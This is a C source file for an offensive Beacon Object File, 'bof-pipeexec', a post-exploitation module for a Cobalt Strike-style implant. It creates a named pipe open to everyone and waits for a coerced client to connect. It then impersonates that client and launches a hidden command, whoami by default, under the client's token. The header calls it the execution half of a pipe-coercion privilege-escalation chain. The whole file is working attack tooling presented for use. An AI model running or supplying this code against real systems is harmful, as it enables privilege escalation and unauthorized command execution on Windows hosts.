/*
 * bof-pipeexec <pipename> [command] [timeout_ms]
 *
 * Named-pipe execution primitive: stand up a pipe, wait for a client to
 * connect, impersonate it and run a command with the client's token.  This is
 * the "execute as the connecting user" half of a pipe coercion chain.
 *
 * Default command is cmd.exe /c whoami.  The client token must be
 * impersonatable (not an identification-only token).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "tokenhelpers.h"

static int run_command(HANDLE imp, const char *cmd)
{
    HANDLE primary = NULL;
    STARTUPINFOA si;
    STARTUPINFOW sw;
    PROCESS_INFORMATION pi;
    char cmdline[2048];

    bof_strncpy(cmdline, cmd, sizeof(cmdline));
    bof_memzero(&si, sizeof(si));
    bof_memzero(&sw, sizeof(sw));
    bof_memzero(&pi, sizeof(pi));
    si.cb = sizeof(si);
    sw.cb = sizeof(sw);
    sw.dwFlags = STARTF_USESHOWWINDOW;
    sw.wShowWindow = SW_HIDE;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    if (imp && ADVAPI32$DuplicateTokenEx(imp, MAXIMUM_ALLOWED, NULL,
                                         SecurityImpersonation, TokenPrimary,
                                         &primary)) {
        if (ADVAPI32$CreateProcessAsUserA(primary, NULL, cmdline, NULL, NULL,
                                          FALSE, CREATE_NEW_CONSOLE, NULL,
                                          NULL, &si, &pi)) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] PID %lu started with CreateProcessAsUser\n",
                         (unsigned long)pi.dwProcessId);
            KERNEL32$CloseHandle(pi.hThread);
            KERNEL32$CloseHandle(pi.hProcess);
            KERNEL32$CloseHandle(primary);
            return 0;
        }
        bof_error_win32("CreateProcessAsUser", KERNEL32$GetLastError(),
                        "SeAssignPrimaryTokenPrivilege may be missing");
        KERNEL32$CloseHandle(primary);
    }

    if (imp) {
        wchar_t wcmd[2048];
        bof_a2w(cmdline, wcmd, 2048);
        if (ADVAPI32$CreateProcessWithTokenW(imp, 1, NULL, wcmd,
                                             CREATE_NEW_CONSOLE, NULL, NULL,
                                             &sw, &pi)) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] PID %lu started with CreateProcessWithTokenW\n",
                         (unsigned long)pi.dwProcessId);
            KERNEL32$CloseHandle(pi.hThread);
            KERNEL32$CloseHandle(pi.hProcess);
            return 0;
        }
        bof_error_win32("CreateProcessWithTokenW", KERNEL32$GetLastError(),
                        "SeImpersonatePrivilege is required to run as the client");
    }
    return -1;
}

static int wait_client(HANDLE pipe, DWORD timeout)
{
    OVERLAPPED ov;
    HANDLE ev;
    DWORD got = 0;
    int rc = -1;

    ev = KERNEL32$CreateEventA(NULL, TRUE, FALSE, NULL);
    if (!ev) return -1;
    bof_memzero(&ov, sizeof(ov));
    ov.hEvent = ev;

    if (KERNEL32$ConnectNamedPipe(pipe, &ov)) {
        rc = 1;
    } else {
        DWORD err = KERNEL32$GetLastError();
        if (err == ERROR_PIPE_CONNECTED) {
            rc = 1;
        } else if (err == ERROR_IO_PENDING) {
            DWORD w = KERNEL32$WaitForSingleObject(ev, timeout);
            if (w == WAIT_OBJECT_0) {
                rc = KERNEL32$GetOverlappedResult(pipe, &ov, &got, FALSE) ? 1 : -1;
            } else if (w == WAIT_TIMEOUT) {
                rc = 0;
            }
        } else {
            bof_error_win32("ConnectNamedPipe", err, "pipe accept failed");
        }
    }
    KERNEL32$CloseHandle(ev);
    return rc;
}

void go(char *args, int alen)
{
    datap parser;
    char *name = NULL;
    int nlen = 0;
    char *cmd = NULL;
    int clen = 0, timeout = 60000;
    char path[512];
    HANDLE pipe;
    PSECURITY_DESCRIPTOR psd = NULL;
    SECURITY_ATTRIBUTES sa;
    ULONG sdlen = 0;
    int rc;

    BeaconDataParse(&parser, args, alen);
    name = BeaconDataExtract(&parser, &nlen);
    cmd = BeaconDataExtract(&parser, &clen);
    timeout = BeaconDataInt(&parser);
    if (!cmd || !cmd[0]) cmd = "cmd.exe /c whoami";
    if (timeout <= 0) timeout = 60000;
    if (timeout > 600000) timeout = 600000;

    if (!name || !name[0])
        bof_snprintf(path, sizeof(path), "\\\\.\\pipe\\bofexec_%lu",
                     (unsigned long)KERNEL32$GetCurrentProcessId());
    else if (bof_strncmp(name, "\\\\.\\pipe\\", 9) == 0 ||
             bof_strncmp(name, "\\\\?\\pipe\\", 9) == 0)
        bof_strncpy(path, name, sizeof(path));
    else
        bof_snprintf(path, sizeof(path), "\\\\.\\pipe\\%s", name);

    bof_memzero(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    if (ADVAPI32$ConvertStringSecurityDescriptorToSecurityDescriptorA(
            "D:(A;;GA;;;AU)(A;;GA;;;WD)", SDDL_REVISION_1, &psd, &sdlen))
        sa.lpSecurityDescriptor = psd;

    pipe = KERNEL32$CreateNamedPipeA(path,
             PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
             PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT,
             1, 4096, 4096, 0, &sa);
    if (psd) KERNEL32$LocalFree(psd);
    if (pipe == INVALID_HANDLE_VALUE) {
        bof_error_win32("CreateNamedPipe", KERNEL32$GetLastError(),
                        "the pipe name may already be in use");
        bof_error_context("pipe", path);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ Pipe execution ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] pipe: %s\n[*] command: %s\n",
                 path, cmd);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] waiting up to %dms for a client\n", timeout);

    rc = wait_client(pipe, (DWORD)timeout);
    if (rc == 0) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[-] no client connected; the coercion did not reach this pipe\n");
    } else if (rc == 1) {
        if (!ADVAPI32$ImpersonateNamedPipeClient(pipe)) {
            bof_error_win32("ImpersonateNamedPipeClient",
                            KERNEL32$GetLastError(),
                            "the client token cannot be impersonated");
        } else {
            HANDLE tok = NULL;
            char line[1024];
            if (ADVAPI32$OpenThreadToken(KERNEL32$GetCurrentThread(),
                                         TOKEN_QUERY | TOKEN_DUPLICATE,
                                         FALSE, &tok)) {
                bof_token_line(tok, line, sizeof(line));
                BeaconPrintf(CALLBACK_OUTPUT, "[+] client: %s\n", line);
            }
            run_command(tok, cmd);
            if (tok) KERNEL32$CloseHandle(tok);
            if (!ADVAPI32$RevertToSelf())
                bof_error_win32("RevertToSelf", KERNEL32$GetLastError(),
                                "thread is still impersonating");
            else
                BeaconPrintf(CALLBACK_OUTPUT, "[*] reverted\n");
        }
    }

    KERNEL32$DisconnectNamedPipe(pipe);
    KERNEL32$CloseHandle(pipe);
}
